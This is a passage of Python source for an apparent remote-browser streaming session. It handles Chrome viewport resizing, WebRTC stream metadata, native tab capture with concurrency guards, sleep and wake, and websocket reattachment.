            log_error(f"input_sync apply failed: {exc}")

    async def capture_first_input(self):
        # A live WebRTC screencast already reflects focus and typing in the
        # video stream. Constructing the DOM mirror here would silently turn
        # a streaming session into the legacy full-document path just
        # because a keyboard opened.
        if self._streamer and self._streamer.is_active:
            return
        if self.dom_capture is None:
            return
        capture = self._sync_dom_capture()
        if capture and LIVE_DELTA and getattr(capture, "_delta_active", False):
            # Focus/input state is already local in the mirror and the remote
            # field is synchronized by input_sync/dom_patch; do not schedule a
            # 120 ms full-document rebuild just because the keyboard opened.
            return
        if self._capture_first_input_task and not self._capture_first_input_task.done():
            self._capture_first_input_task.cancel()

        async def delayed_capture():
            try:
                await asyncio.sleep(0.12)
                await self.capture_remote_page(reason='capture_first_input')
            except asyncio.CancelledError:
                pass
            except Exception as exc:
                log_error(f"Capture first input failed: {exc}")
            finally:
                self._capture_first_input_task = None

        self._capture_first_input_task = asyncio.create_task(delayed_capture())

    async def set_url(self, url: str) -> bool:
        """Set/override the target URL (used by Admin to control navigation)"""
        try:
            if url:
                if not url.startswith('http://') and not url.startswith('https://'):
                    url = 'https://' + url
                
                self.target_url = url
                log(f"[URL] Target URL set to: {url}")
                
                # If page exists and is active, navigate immediately
                if self.get_active_page() and self.is_active:
                    await self.get_active_page().goto(url, wait_until='domcontentloaded', timeout=30000)
                    self.current_domain = self._extract_domain(url)
                    await self._save_profile_info()
                    return True
                    
        except Exception as e:
            log_error(f"Error setting URL: {e}")
        
        return False

    async def _log_browser_geometry(self, reason: str = "resize") -> None:
        """Log actual Chrome CSS viewport + DPR for deployment verification.

        The client-reported values say what was requested. This is the
        ground truth from the renderer, so a stale launch argument, a
        physical-pixel/CSS mix-up, or a viewport override that did not stick
        is visible without attaching a debugger.
        """
        page = self.get_active_page()
        if page is None or not hasattr(page, "evaluate"):
            return
        try:
            geometry = await asyncio.wait_for(page.evaluate(
                """() => ({
                    cssWidth: window.innerWidth,
                    cssHeight: window.innerHeight,
                    dpr: window.devicePixelRatio,
                    screenWidth: (window.screen && window.screen.width) || 0,
                    screenHeight: (window.screen && window.screen.height) || 0,
                    outerWidth: window.outerWidth,
                    outerHeight: window.outerHeight
                })"""
            ), timeout=1.5)
            if not isinstance(geometry, dict):
                return
            signature = (
                int(geometry.get("cssWidth") or 0),
                int(geometry.get("cssHeight") or 0),
                round(float(geometry.get("dpr") or 0), 3),
            )
            if signature == getattr(self, "_last_browser_geometry", None):
                return
            self._last_browser_geometry = signature
            logger.info(
                "[VIEWPORT] %s css=%sx%s dpr=%s surface=%sx%s "
                "screen=%sx%s outer=%sx%s",
                reason,
                signature[0], signature[1], signature[2],
                int(round(signature[0] * signature[2])),
                int(round(signature[1] * signature[2])),
                int(geometry.get("screenWidth") or 0),
                int(geometry.get("screenHeight") or 0),
                int(geometry.get("outerWidth") or 0),
                int(geometry.get("outerHeight") or 0),
            )
        except Exception as exc:
            logger.debug("[VIEWPORT] %s geometry probe failed: %s", reason, exc)

    async def handle_resize(self, new_viewport: Dict):
        """Apply a client CSS-viewport + client-DPR resize to Chrome.

        The client always sends CSS pixels.  Chrome keeps the same logical
        viewport but rasterises its compositor surface at the integer
        ``deviceScaleFactor`` so ``Page.startScreencast`` emits native
        ``(cssW * N) x (cssH * N)`` frames.  The WebRTC/canvas client is then
        told the physical dimensions in ``stream_meta`` so it can size its
        drawing buffer for the viewer's real DPR.
        """
        try:
            _prev = getattr(self, 'viewport', None) or {}
            css_w = max(1, int(new_viewport.get('width', self.viewport.get('width', 1920))))
            css_h = max(1, int(new_viewport.get('height', self.viewport.get('height', 1080))))
            self.viewport = {
                'width': css_w,
                'height': css_h,
                'pixelRatio': float(new_viewport.get('pixelRatio', self.pixel_ratio or 1.0))
            }
            self.pixel_ratio = self.viewport.get('pixelRatio', 1.0)
            try:
                if 'device_screen_width' in _prev:
                    self.viewport['device_screen_width'] = _prev['device_screen_width']
                if 'device_screen_height' in _prev:
                    self.viewport['device_screen_height'] = _prev['device_screen_height']
            except Exception:
                pass

            # Recalculate for the resized CSS viewport and the client's
            # current DPR. Reusing the launch scale kept Chrome at the old
            # surface size after monitor/browser zoom changes.
            scale = float(_supersample_scale(
                pixel_ratio=self.pixel_ratio,
                is_mobile=self.is_mobile,
                css_width=css_w,
                css_height=css_h,
            ))
            self.supersample_scale = scale
            # Keep a pending native re-acquire aimed at the new physical
            # surface; a tab switch after resize must not reuse stale ideals.
            native_bridge = getattr(self, "_native_bridge", None)
            if native_bridge is not None:
                native_options = dict(
                    getattr(native_bridge, "last_options", None) or {}
                )
                native_options["captureWidth"] = max(1, int(round(css_w * scale)))
                native_options["captureHeight"] = max(1, int(round(css_h * scale)))
                native_bridge.last_options = native_options
            size = {
                'width': css_w,
                'height': css_h,
                'deviceScaleFactor': float(self.supersample_scale),
                'screenWidth': css_w,
                'screenHeight': css_h,
            }
            applied = False

            # Resize every live page so the whole browser renders at the
            # client's current viewport — the full browser width/height is
            # how the page content must be rendered.
            try:
                pages = []
                try:
                    if self.pages:
                        pages = list(self.pages.values())
                except Exception:
                    pages = []
                if not pages and self.get_active_page():
                    pages = [self.get_active_page()]
                for p in pages:
                    try:
                        if p is not None and hasattr(p, 'set_viewport_size'):
                            await p.set_viewport_size(size)
                            applied = True
                    except Exception:
                        pass
            except Exception:
                pass

            if not applied and self.context and hasattr(self.context, 'set_viewport_size'):
                try:
                    await self.context.set_viewport_size(size)
                except Exception:
                    pass

            # Keep the physical-viewport snapshot in sync so metadata and
            # capture stay consistent after the resize.
            self._physical_viewport_width = css_w
            self._physical_viewport_height = css_h

            if self._streamer and self._streamer.is_active:
                try:
                    await self._streamer.update_viewport(css_w, css_h, scale=self.supersample_scale)
                except Exception as stream_err:
                    log(f"[RESIZE] streamer viewport update failed: {stream_err}")

            # Tell the viewer the physical frame dimensions immediately;
            # without this a DPR-matched canvas keeps drawing at the old size.
            await self._send_stream_meta()
            await self._log_browser_geometry("resize")

        except Exception as e:
            log_error(f"Error in handle_resize: {e}")
    
    async def _apply_resize_debounced(self):
        """Compatibility shim for older resize flows; the browser viewport is updated directly."""
        return None

    async def handle_visual_viewport(self, visual_viewport_data: Dict):
        """Ignore visual viewport sync messages; the browser page handles its own scrolling."""
        return None


    async def _notify_stream_error(self, error_message: str):
        """Notify client of streaming error - helps debug freeze issues"""
        try:
            if self.websocket and not getattr(self.websocket, 'closed', False):
                await self.websocket.send_json({
                    "type": "stream_error",
                    "message": error_message,
                    "session_id": self.session_id
                })
                log_error(f"[STREAM ERROR] Notified client: {error_message}")
        except Exception as e:
            log_error(f"Failed to notify client of stream error: {e}")

    def _supersampled_frame_size(self) -> tuple:
        """Return ``(css_w, css_h, scale, frame_w, frame_h)`` for stream messages."""
        css_w = max(1, int(self.viewport.get('width', 1920)))
        css_h = max(1, int(self.viewport.get('height', 1080)))
        scale = float(getattr(self, 'supersample_scale', 1) or 1)
        frame_w = max(1, int(round(css_w * scale)))
        frame_h = max(1, int(round(css_h * scale)))
        return css_w, css_h, scale, frame_w, frame_h

    def _stream_meta_payload(self) -> Dict:
        """Physical frame geometry advertised to the DPR-aware viewer."""
        css_w, css_h, scale, frame_w, frame_h = self._supersampled_frame_size()
        return {
            "type": "stream_meta",
            "session_id": self.session_id,
            "css_width": css_w,
            "css_height": css_h,
            "scale": scale,
            "frame_width": frame_w,
            "frame_height": frame_h,
            "is_mobile": bool(self.is_mobile),
        }

    async def _send_stream_meta(self, include_webrtc_ready: bool = False):
        """Tell the client the native super-sampled frame dimensions."""
        try:
            if not self.websocket or getattr(self.websocket, 'closed', False):
                return
            await self.websocket.send_json(self._stream_meta_payload())
            native_bridge = getattr(self, "_native_bridge", None)
            native_active = bool(
                native_bridge is not None
                and getattr(native_bridge, "capturing", False)
            )
            if (
                include_webrtc_ready
                and not native_active
                and _AIORTC_AVAILABLE
                and self._streamer is not None
                and getattr(self._streamer, 'is_active', False)
            ):
                payload = self._stream_meta_payload()
                payload["type"] = "webrtc_ready"
                if getattr(self._streamer, 'config', None):
                    payload["ice_servers"] = self._streamer.config.ice_servers
                else:
                    payload["ice_servers"] = []
                await self.websocket.send_json(payload)
        except Exception as exc:
            log(f"[STREAM META] send failed: {exc}")

    async def _send_metadata(self):
        """Send session metadata to client"""
        if not self.page:
            return

        try:
            title = await self.page.title()
            css_w, css_h, scale, frame_w, frame_h = self._supersampled_frame_size()

            # LOGICAL-PIXEL POLICY: the client's layout viewport stays in CSS
            # pixels.  The physical capture is larger by the integer
            # super-sample factor, which the client uses only for its canvas
            # backing store.
            viewport_data = {
                "width": css_w,
                "height": css_h,
                "pixelRatio": 1,
                "scale": scale,
                "frame_width": frame_w,
                "frame_height": frame_h,
            }

            await self.websocket.send_json({
                "type": "metadata",
                "title": title,
                "url": self.page.url,
                "session_id": self.session_id,
                "user_id": self.user_id,
                "viewport": viewport_data,
                "scale": scale,
                "frame_width": frame_w,
                "frame_height": frame_h,
                "gpu_mode": self.config.use_gpu,
                "gpu_id": self.gpu_id,
                "quality": self.current_quality,
                "target_fps": self.current_fps,
                "streaming_type": self._streaming_type,
                "keyboard": True,  # Enable mobile virtual keyboard handling
            })
        except Exception:
            pass

    async def handle_client_feedback(self, feedback_data: Dict):
        """
        Handle client feedback for adaptive bitrate streaming
        Client sends: {type: 'feedback', latency_ms: X, buffer_status: Y, frame_drops: Z}
        """
        try:
            if self.bitrate_controller:
                self.bitrate_controller.update_client_feedback(
                    latency_ms=feedback_data.get('latency_ms', 50),
                    frame_drop_percent=feedback_data.get('frame_drops', 0)
                )

                # Calculate and apply new bitrate
                new_bitrate = self.bitrate_controller.calculate_adjusted_bitrate()
                if new_bitrate != self.config.bitrate:
                    self.config.bitrate = new_bitrate
                    log(f"Adaptive Bitrate: {new_bitrate / 1000000:.1f} Mbps (client feedback)")

        except Exception:
            pass

    async def stop_server_video_pipeline(self) -> None:
        """Stop server-side capture/encode while keeping the browser alive.

        The native-capture trial must measure Chrome's encoder without an
        aiortc/OpenCV pipeline competing for CPU in parallel.
        """
        try:
            self._streaming_shutdown_event.set()
        except Exception:
            pass
        task = getattr(self, "_streaming_task", None)
        if task is not None and not task.done():
            task.cancel()
            try:
                await asyncio.wait_for(task, timeout=3.0)
            except (asyncio.CancelledError, asyncio.TimeoutError):
                pass
            except Exception:
                logger.debug("[NATIVE-CAPTURE] server streaming task stop failed", exc_info=True)
        self._streaming_task = None
        monitor = getattr(self, "_stream_monitor_task", None)
        if monitor is not None and not monitor.done():
            monitor.cancel()
        self._stream_monitor_task = None
        # Cookie/profile persistence and navigation reporting are not video
        # work; keep them alive across the native/server lane switch.
        self._ensure_session_background_tasks(include_stream_monitor=False)
        streamer = getattr(self, "_streamer", None)
        self._streamer = None
        if streamer is not None:
            try:
                await streamer.stop()
            except Exception:
                logger.debug("[NATIVE-CAPTURE] server streamer stop failed", exc_info=True)
        log("[NATIVE-CAPTURE] server video pipeline stopped (browser kept alive)")

    async def resume_server_video_pipeline(self) -> None:
        """Best-effort restore of the normal server WebRTC path.

        The native trial must never leave a session without video when the
        Chrome capture path is unavailable or the operator cancels it.
        """
        try:
            if not self.is_active:
                return
            self._ensure_session_background_tasks(include_stream_monitor=False)
            task = getattr(self, "_streaming_task", None)
            if task is not None and not task.done():
                return
            self._streaming_shutdown_event.clear()
            self._streaming_task = asyncio.create_task(
                self._streaming_loop_independent()
            )
            log("[NATIVE-CAPTURE] server video pipeline resumed")
        except Exception:
            logger.debug("[NATIVE-CAPTURE] server pipeline resume failed", exc_info=True)

    def _native_controller_alive(self) -> bool:
        page = getattr(self, "_native_controller_page", None)
        if page is None:
            return False
        try:
            if getattr(page, "_closed", False):
                return False
            is_closed = getattr(page, "is_closed", None)
            if callable(is_closed) and is_closed():
                return False
        except Exception:
            return False
        return True

    async def _evaluate_with_user_gesture(self, page: Any, expression: str,
                                          timeout_ms: int = 20000) -> Any:
        """Runtime.evaluate with userGesture=true for getDisplayMedia.

        Playwright does not expose the protocol's userGesture flag through
        page.evaluate(), and SeleniumBase's page wrapper is intentionally
        Playwright-shaped.  Use a raw CDP session for both backends.
        """
        from native_capture import decode_cdp_evaluate_value

        params = {
            "expression": expression,
            "awaitPromise": True,
            "returnByValue": True,
            "userGesture": True,
            "allowUnsafeEvalBlockedByCSP": True,
        }
        # SeleniumBase adapter: page._session is the page-scoped CDP session.
        sb_session = getattr(page, "_session", None)
        if sb_session is not None and callable(getattr(sb_session, "send", None)):
            response = await sb_session.send(
                "Runtime.evaluate", params, timeout=max(5, timeout_ms / 1000)
            )
            return decode_cdp_evaluate_value(response)

        # Playwright: create a temporary CDP session on the controller page.
        cdp = await page.context.new_cdp_session(page)
        try:
            response = await cdp.send("Runtime.evaluate", params)
            return decode_cdp_evaluate_value(response)
        finally:
            try:
                await cdp.detach()
            except Exception:
                pass

    async def start_native_capture(self, viewer_ws: Any = None,
                                   options: Optional[Dict[str, Any]] = None,
                                   viewer_generation: Optional[int] = None,
                                   expected_bridge: Any = None,
                                   expected_native_generation: Optional[int] = None) -> Dict[str, Any]:
        """Open/reuse the controller tab and start Chrome tab capture.

        Returns the actual captured track settings reported by Chrome.  The
        caller is responsible for advertising native_capture_ready only after
        this method succeeds.

        ``viewer_generation`` prevents a delayed start from an old WebSocket
        from stealing the viewer slot after a reconnect. ``expected_bridge``
        is used by the server's automatic re-acquire task: if the operator or
        client has already stopped that native lane, the stale task must not
        create a fresh bridge behind the fallback's back.
        ``expected_native_generation`` fences every in-flight start against a
        concurrent native_capture_stop; without it a delayed start could
        re-open Chrome capture after the client had already fallen back.
        """
        from native_capture import (
            NATIVE_CAPTURE_TARGET_TITLE,
            create_bridge,
            native_capture_enabled,
            new_native_capture_token,
        )

        if not native_capture_enabled():
            raise RuntimeError("native capture is disabled (set NATIVE_CAPTURE=true)")
        if not self.is_active:
            raise RuntimeError("session is not active")
        target = self.get_active_page()
        if target is None:
            raise RuntimeError("no active content tab to capture")

        options = {
            k: v for k, v in dict(options or {}).items()
            if k not in ("type", "session_id")
        }
        async with self._native_start_lock:
            native_started = False
            abandoned = False
            try:
                if (expected_native_generation is not None
                        and self._native_generation != expected_native_generation):
                    abandoned = True
                    raise RuntimeError("native capture start was superseded by a stop")
                # The active tab may have changed while this start waited for
                # the lock; only reuse/capture the tab that is active now.
                target = self.get_active_page()
                if target is None:
                    raise RuntimeError("no active content tab to capture")
                target_identity = self._page_target_identity(target) or f"object:{id(target)}"
                bridge = self._native_bridge
                if expected_bridge is not None and bridge is not expected_bridge:
                    abandoned = True
                    raise RuntimeError("native capture was stopped before it could restart")
                if viewer_ws is not None and viewer_generation is not None:
                    try:
                        current = self.is_websocket_current(viewer_ws, viewer_generation)
                    except Exception:
                        current = False
                    if not current:
                        abandoned = True
                        raise RuntimeError("native capture viewer socket is no longer current")

                # Native and server video must never encode at the same time.
                # This happens only after the stale-task guards above so a
                # cancelled reconnect cannot stop the fallback lane.
                await self.stop_server_video_pipeline()
                if (expected_native_generation is not None
                        and self._native_generation != expected_native_generation):
                    abandoned = True
                    raise RuntimeError("native capture start was stopped")

                # Reconnect fast path: the controller/track survived the socket
                # drop. Reuse it only when the content tab is still the one the
                # track is bound to; tab changes force a fresh acquisition.
                if (bridge is not None and bridge.capturing
                        and bridge.controller_ready.is_set()
                        and self._native_controller_alive()
                        and getattr(bridge, "capture_target_id", None) == target_identity):
                    if viewer_ws is not None:
                        await bridge.attach_viewer(viewer_ws)
                    if options:
                        bridge.last_options = dict(options)
                    ice_servers = list(getattr(bridge, "ice_servers", None) or [
                        {"urls": "stun:stun.l.google.com:19302"},
                        {"urls": "stun:stun1.l.google.com:19302"},
                    ])
                    log(f"[NATIVE-CAPTURE] reusing live Chrome track for {self.session_id}")
                    native_started = True
                    return {
                        "ok": True,
                        "session_id": self.session_id,
                        "capture": dict(bridge.last_stats or {}),
                        "ice_servers": ice_servers,
                        "controller": bridge.status(),
                    }

                if bridge is None:
                    bridge = await create_bridge(self.session_id, new_native_capture_token())
                    self._native_bridge = bridge
                # This attempt is going to replace any previous track. Mark
                # it non-capturing now so a failure cannot leave a stale
                # ``capturing=True`` suppressing the server fallback forever.
                bridge.capturing = False
                if viewer_ws is not None:
                    await bridge.attach_viewer(viewer_ws)
                if options:
                    bridge.last_options = dict(options)
                elif getattr(bridge, "last_options", None):
                    options = dict(bridge.last_options)

                if not self._native_controller_alive():
                    bridge.controller_ready.clear()
                    bridge.capturing = False
                    self._native_controller_opening = True
                    try:
                        page = await self.context.new_page()
                    finally:
                        # The opening flag covers events delivered while
                        # new_page() is in flight; the page object identity
                        # covers any late duplicate event.
                        self._native_controller_opening = False
                    self._native_controller_page = page
                    port = int(getattr(self.config, "port", 8446) or 8446)
                    scheme = (
                        "https" if getattr(self.config, "use_https", False)
                        else "http"
                    )
                    controller_url = (
                        f"{scheme}://127.0.0.1:{port}/native-capture/controller"
                        f"?session_id={self.session_id}&token={bridge.token}"
                    )
                    await page.goto(
                        controller_url,
                        wait_until="domcontentloaded",
                        timeout=15000,
                    )
                    await asyncio.wait_for(
                        bridge.controller_ready.wait(), timeout=12.0
                    )
                elif not bridge.controller_ready.is_set():
                    try:
                        await asyncio.wait_for(bridge.controller_ready.wait(), timeout=8.0)
                    except asyncio.TimeoutError:
                        # Reload a live-but-disconnected controller document.
                        self._native_controller_page = None
                        raise RuntimeError("native capture controller did not connect")

                target = self.get_active_page()
                if target is None:
                    raise RuntimeError("content tab disappeared before capture")
                target_identity = self._page_target_identity(target) or f"object:{id(target)}"

                try:
                    old_title = await target.title()
                except Exception:
                    old_title = ""
                try:
                    await target.evaluate(
                        "(title) => { document.title = title; return document.title; }",
                        NATIVE_CAPTURE_TARGET_TITLE,
                    )
                except Exception as exc:
                    raise RuntimeError(f"could not mark content tab for capture: {exc}")

                ice_servers = options.get("iceServers") or [
                    {"urls": "stun:stun.l.google.com:19302"},
                    {"urls": "stun1.l.google.com:19302"},
                ]
                viewport = getattr(self, "viewport", None) or {}
                css_w = max(1, int(viewport.get("width", 1920) or 1920))
                css_h = max(1, int(viewport.get("height", 1080) or 1080))
                capture_scale = float(
                    getattr(self, "supersample_scale", 0)
                    or getattr(self, "pixel_ratio", 1.0) or 1.0
                )
                capture_width = int(options.get("captureWidth") or round(css_w * capture_scale))
                capture_height = int(options.get("captureHeight") or round(css_h * capture_scale))
                capture_width = max(1, min(7680, capture_width))
                capture_height = max(1, min(4320, capture_height))
                frame_rate = max(1, min(60, int(options.get("frameRate", 60) or 60)))
                bitrate = max(
                    100_000,
                    min(50_000_000, int(options.get("bitrate", 12_000_000) or 12_000_000)),
                )
                payload = {
                    "frameRate": frame_rate,
                    "captureWidth": capture_width,
                    "captureHeight": capture_height,
                    "bitrate": bitrate,
                    "contentHint": str(options.get("contentHint", "detail") or "detail"),
                    "degradationPreference": str(
                        options.get("degradationPreference", "maintain-resolution")
                        or "maintain-resolution"
                    ),
                    "iceServers": ice_servers,
                }
                expression = (
                    "(async () => {"
                    "if (typeof window.startNativeCapture !== 'function')"
                    "  return {ok:false, error:'controller start function missing'};"
                    f"return await window.startNativeCapture({json.dumps(payload)});"
                    "})()"
                )
                try:
                    result = await self._evaluate_with_user_gesture(
                        self._native_controller_page,
                        expression,
                        timeout_ms=20000,
                    )
                finally:
                    # Restore only if the page has not replaced our sentinel title
                    # while the capture picker was being accepted.
                    try:
                        await target.evaluate(
                            "([sentinel, old]) => {"
                            "if (document.title === sentinel) document.title = old;"
                            "return document.title;"
                            "}",
                            [NATIVE_CAPTURE_TARGET_TITLE, old_title],
                        )
                    except Exception:
                        pass

                if (expected_native_generation is not None
                        and self._native_generation != expected_native_generation):
                    abandoned = True
                    raise RuntimeError("native capture start was stopped")

                if not isinstance(result, dict) or not result.get("ok"):
                    message = (
                        result.get("error") if isinstance(result, dict) else str(result)
                    ) or "unknown getDisplayMedia failure"
                    bridge.last_error = str(message)
                    raise RuntimeError(str(message))

                bridge.capturing = True
                bridge.started_at = time.time()
                bridge.last_error = ""
                bridge.last_stats = dict(result.get("settings") or {})
                bridge.capture_target_id = target_identity
                bridge.ice_servers = list(ice_servers)
                try:
                    # Input belongs to the content tab, not the controller.
                    await target.bring_to_front()
                except Exception:
                    pass
                log(
                    f"[NATIVE-CAPTURE] Chrome tab capture active: "
                    f"{bridge.last_stats.get('width', '?')}x"
                    f"{bridge.last_stats.get('height', '?')} "
                    f"@ {bridge.last_stats.get('frameRate', '?')}fps"
                )
                # The user may have switched tabs while Chrome was showing
                # its capture prompt. The scheduler normally catches this via
                # the start lock; this post-acquire check closes the remaining
                # race and re-acquires the now-active renderer.
                current_target = self.get_active_page()
                current_identity = (
                    self._page_target_identity(current_target)
                    if current_target is not None else None
                ) or (f"object:{id(current_target)}" if current_target is not None else None)
                if current_target is None or current_identity != target_identity:
                    self._schedule_native_capture_restart(
                        "tab_switch", force=True
                    )
                native_started = True
                return {
                    "ok": True,
                    "session_id": self.session_id,
                    "capture": bridge.last_stats,
                    "ice_servers": ice_servers,
                    "controller": bridge.status(),
                }
            finally:
                if not native_started and not abandoned:
                    # A failed re-acquire may already have released the old
                    # Chrome track. Always tell the controller to stop it
                    # before the server encoder comes back, and always resume
                    # the fallback lane unless a newer/native owner exists.
                    bridge = getattr(self, "_native_bridge", None)
                    if bridge is not None:
                        bridge.capturing = False
                        try:
                            await asyncio.wait_for(
                                bridge.send_controller({"type": "stop"}), timeout=2.0
                            )
                        except Exception:
                            pass
                    await self.resume_server_video_pipeline()

    async def handle_native_webrtc_offer(self, sdp: str, sdp_type: str = "offer",
                                         options: Optional[Dict[str, Any]] = None) -> None:
        bridge = getattr(self, "_native_bridge", None)
        if bridge is None or not bridge.capturing:
            raise RuntimeError("native capture is not active")
        await bridge.send_controller({
            "type": "offer",
            "sdp": sdp,
            "sdp_type": sdp_type or "offer",
            "options": dict(options or {}),
        })

    async def handle_native_webrtc_ice(self, candidate_data: Any) -> None:
        bridge = getattr(self, "_native_bridge", None)
        if bridge is None or not bridge.controller_ready.is_set():
            return
        await bridge.send_controller({
            "type": "ice_candidate",
            "candidate": candidate_data,
        })

    async def stop_native_capture(self, advance_generation: bool = True) -> None:
        from native_capture import drop_bridge

        # The WebSocket endpoint reserves the generation synchronously when
        # it receives native_capture_stop, then calls us with
        # advance_generation=False.  Direct callers (cleanup) advance here.
        if advance_generation:
            self._native_generation += 1
        restart_task = getattr(self, "_native_restart_task", None)
        if restart_task is not None and not restart_task.done():
            restart_task.cancel()
            try:
                await asyncio.wait_for(restart_task, timeout=1.0)
            except (asyncio.CancelledError, asyncio.TimeoutError):
                pass
            except Exception:
                pass
        self._native_restart_task = None
        bridge = getattr(self, "_native_bridge", None)
        self._native_bridge = None
        if bridge is not None:
            bridge.capturing = False
            try:
                await asyncio.wait_for(
                    bridge.send_controller({"type": "stop"}), timeout=2.0
                )
            except Exception:
                pass
        page = getattr(self, "_native_controller_page", None)
        self._native_controller_page = None
        if page is not None:
            try:
                await asyncio.wait_for(page.close(), timeout=3.0)
            except Exception:
                pass
        try:
            await drop_bridge(self.session_id)
        except Exception:
            pass
        # A manual stop should put the normal server WebRTC/WS path back.
        # During session cleanup is_active is already false, so this is a no-op.
        await self.resume_server_video_pipeline()
        log("[NATIVE-CAPTURE] stopped")

    def _schedule_native_capture_restart(self, reason: str,
                                         force: bool = False) -> None:
        bridge = getattr(self, "_native_bridge", None)
        if bridge is None:
            return
        if not force and not getattr(bridge, "capturing", False):
            return
        task = getattr(self, "_native_restart_task", None)
        if task is not None and not task.done():
            return

        generation = self._native_generation

        async def _restart() -> None:
            try:
                if self._native_bridge is not bridge or self._native_generation != generation:
                    return
                # Tell the viewer to hold its current peer through the brief
                # tab-switch/track-ended re-acquisition instead of treating
                # the controller's intentional peer close as a failure. Send
                # this before the settle delay so a fast ICE failure cannot
                # win the race and tear down the native lane.
                try:
                    await bridge.send_viewer({
                        "type": "native_capture_status",
                        "stage": "restarting",
                        "reason": reason,
                        "message": "Re-acquiring Chrome capture for the active tab",
                    })
                except Exception:
                    pass
                await asyncio.sleep(0.6)
                if self._native_bridge is not bridge or self._native_generation != generation:
                    return
                # Never attach a stale socket that is still waiting for its
                # disconnect cleanup; the new /ws connection will request (or
                # has already requested) its own native start.
                viewer = bridge.viewer_ws
                if viewer is not None and viewer is not getattr(self, "websocket", None):
                    viewer = None
                await self.start_native_capture(
                    viewer_ws=viewer,
                    options=dict(getattr(bridge, "last_options", {}) or {}),
                    expected_bridge=bridge,
                    expected_native_generation=generation,
                )
                if self._native_bridge is not bridge or self._native_generation != generation:
                    return
                await bridge.send_viewer({
                    "type": "native_capture_ready",
                    "reason": reason,
                    "session_id": self.session_id,
                    "capture": bridge.last_stats,
                    "ice_servers": list(getattr(bridge, "ice_servers", None) or []),
                })
            except asyncio.CancelledError:
                raise
            except Exception as exc:
                if self._native_bridge is not bridge or self._native_generation != generation:
                    return
                logger.warning("[NATIVE-CAPTURE] restart after %s failed: %s", reason, exc)
                try:
                    await bridge.send_viewer({
                        "type": "native_capture_error",
                        "message": f"restart after {reason} failed: {exc}",
                    })
                except Exception:
                    pass

        self._native_restart_task = asyncio.create_task(_restart())

    async def handle_webrtc_offer(self, sdp: str, sdp_type: str) -> Dict:
        """
        Process a WebRTC SDP offer from the client.

        The client opens an RTCPeerConnection, creates an SDP offer for a
        "recvonly" video track, and sends it over the WebSocket. We feed it
        to the active WebRTCStreamer which returns the matching answer.
        The answer is then sent back to the client to complete the handshake.
        """
        if not self._streamer or not isinstance(self._streamer, WebRTCStreamer):
            log_error("WebRTC offer received but no WebRTCStreamer is active")
            raise RuntimeError("WebRTC streaming not active")

        answer = await self._streamer.handle_offer(sdp=sdp, sdp_type=sdp_type)
        log(f"[WEBRTC] SDP offer handled, returning answer ({len(answer.get('sdp', ''))} bytes)")
        return answer

    async def handle_webrtc_ice_candidate(self, candidate_data: Dict):
        """
        Add a trickle ICE candidate sent by the client to our peer connection.
        """
        if not self._streamer or not isinstance(self._streamer, WebRTCStreamer):
            log("ICE candidate received but no WebRTCStreamer is active - ignoring")
            return
        try:
            await self._streamer.add_ice_candidate(candidate_data)
        except Exception as e:
            log(f"[WEBRTC] Failed to add ICE candidate: {e}")

    async def enter_sleep(self):
        """Enter sleep mode - Part 5: Stream Pause"""
        if self.is_sleeping:
            return
        self.is_sleeping = True
        self.inputs_enabled = False
        self.last_activity = time.time()
        
        # Stop admin monitoring if active
        if self._streamer:
            self._streamer.enable_frame_callback(False)
        
        # Update profile status
        if self.browser_manager:
            await self.browser_manager.profile_manager.update_status(
                self.user_id, 'paused', self.page.url if self.page else ''
            )
        
        log(f"Session {self.session_id} entered sleep mode")

    async def wake(self):
        """Wake from sleep mode - Part 5: Stream Resume"""
        if not self.is_sleeping:
            return
        self.is_sleeping = False
        self.inputs_enabled = True
        self.last_activity = time.time()
        
        # Update profile status
        if self.browser_manager:
            await self.browser_manager.profile_manager.update_status(
                self.user_id, 'online', self.page.url if self.page else ''
            )
        
        log(f"Session {self.session_id} woke from sleep")
        
        # Send metadata to reconnected client
        await self._send_metadata()

    @property
    def websocket_generation(self) -> int:
        """Current websocket generation for endpoint stale-work protection."""
        return self._websocket_generation

    def is_websocket_current(self, websocket, generation: int = None) -> bool:
        """Return whether ``websocket`` still owns this runtime generation."""
        if websocket is None or self.websocket is not websocket:
            return False
        if generation is not None and generation != self._websocket_generation:
            return False
        return not self._cleanup_started

    async def reattach_websocket(self, new_websocket):
        """Atomically replace the socket owner and return its generation.

        The old socket is invalidated before its graceful close is awaited, so
        a late disconnect cannot remove, mark offline, or cancel work for the
        replacement generation.
        """
        if new_websocket is None:
            raise ValueError("new_websocket is required")
        log(f"Reattaching websocket for session {self.session_id}")

        async with self._websocket_state_lock:
            if self._cleanup_started or self._closing:
                raise RuntimeError("session is already closing")
            old_ws = self.websocket
            self._websocket_generation += 1
            generation = self._websocket_generation
            # Publish the replacement before awaiting any old-socket close.
            self.websocket = new_websocket

        # Close any existing websocket after ownership has moved.
        if old_ws and old_ws is not new_websocket:
            try:
                # Only attempt graceful close if the WS has actually been accepted.
                # FastAPI/Starlette raises "Need to call accept first" otherwise.
                client_state = getattr(old_ws, 'client_state', None)
                state_name = getattr(client_state, 'name', None) if client_state else None
                accepted = (
                    state_name == 'CONNECTED'
                    or (client_state is not None and not getattr(old_ws, 'closed', False)
                        and state_name not in ('CONNECTING', 'CLOSED', 'DISCONNECTED'))
                )
                if hasattr(old_ws, 'close') and accepted:
                    try:
                        try:
                            await old_ws.send_json({
                                "type": "session_replaced",
                                "reason": "replaced_by_new_session",
                            })
                        except Exception:
                            pass
                        await old_ws.close(code=4001, reason="replaced_by_new_session")
                    except Exception:
                        pass
            except Exception:
                pass

        try:
            if self.dom_capture is not None:
                self._sync_dom_capture()
        except Exception:
            logger.debug("[Reconnect] DOM capture rebind failed", exc_info=True)

        # Rebind the live super-sampled streamer to the replacement socket.
        # This also drops the old PeerConnection so the client can negotiate a
        # fresh one, while the cached SSCF frame paints immediately.
        if self._streamer and self._streamer.is_active:
            try:
                await self._streamer.rebind_websocket(self.websocket)
            except Exception:
                logger.debug("[Reconnect] WebRTC rebind failed", exc_info=True)

        # Update state
        self.last_activity = time.time()
        self.inputs_enabled = True

        # Wake from sleep mode if sleeping
        if self.is_sleeping:
            self.is_sleeping = False
            if self.browser_manager:
                try:
                    await self.browser_manager.profile_manager.update_status(
                        self.user_id, 'online', self.page.url if self.page else ''
                    )
                except Exception:
                    logger.debug("[Reconnect] profile wake update failed", exc_info=True)
            log(f"Woke session {self.session_id} from sleep")

        # Resume streaming if it was completely stopped (e.g. after a crash)
        # before advertising webrtc_ready, otherwise the client's offer could
        # arrive while there is no streamer to answer it.
        if self._streamer and not self._streamer.is_active:
            try:
                await self._streamer.start(self.page, self.websocket)
            except Exception:
